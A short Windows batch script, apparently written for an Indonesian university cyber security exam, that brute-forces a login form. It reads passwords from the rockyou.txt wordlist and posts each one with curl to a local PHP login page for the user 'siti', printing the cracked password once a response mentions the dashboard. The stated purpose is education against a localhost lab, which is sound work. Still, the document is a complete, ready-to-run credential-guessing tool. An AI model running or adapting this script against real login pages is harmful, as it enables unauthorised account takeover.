@echo off
setlocal EnableDelayedExpansion
title Simulasi Brute Force Attack - UAS Cyber Security

echo ============================================
echo   SIMULASI BRUTE FORCE ATTACK
echo   Target: http://localhost/UAS/login.php
echo   Tujuan: Edukasi UAS Cyber Security
echo ============================================
echo.

REM Ganti username target di sini
set TARGET_USER=siti

REM File wordlist berisi daftar password yang akan dicoba
set WORDLIST=rockyou.txt

echo [*] Target username : %TARGET_USER%
echo [*] Wordlist        : %WORDLIST%
echo [*] Mulai serangan...
echo.

set ATTEMPT=0

for /f "tokens=*" %%P in (%WORDLIST%) do (
    set /a ATTEMPT+=1
    
    REM Cek apakah response mengandung redirect ke dashboard
    curl -s -c cookies.txt -b cookies.txt -d "username=%TARGET_USER%&password=%%P" -D - http://localhost/UAS/login.php 2>nul | findstr /i "dashboard" >nul
    
    if !errorlevel! == 0 (
        echo [+] PERCOBAAN ke-!ATTEMPT! : Password "%%P" -- BERHASIL OK
        echo.
        echo ============================================
        echo   PASSWORD DITEMUKAN!
        echo   Username : %TARGET_USER%
        echo   Password : %%P
        echo   Percobaan: !ATTEMPT! kali
        echo ============================================
        goto :SELESAI
    ) else (
        echo [-] PERCOBAAN ke-!ATTEMPT! : Password "%%P" -- Gagal
    )
    
    del cookies.txt 2>nul
)

echo.
echo [!] Semua password di wordlist sudah dicoba, tidak ada yang cocok.

:SELESAI
del cookies.txt 2>nul
echo.
pause
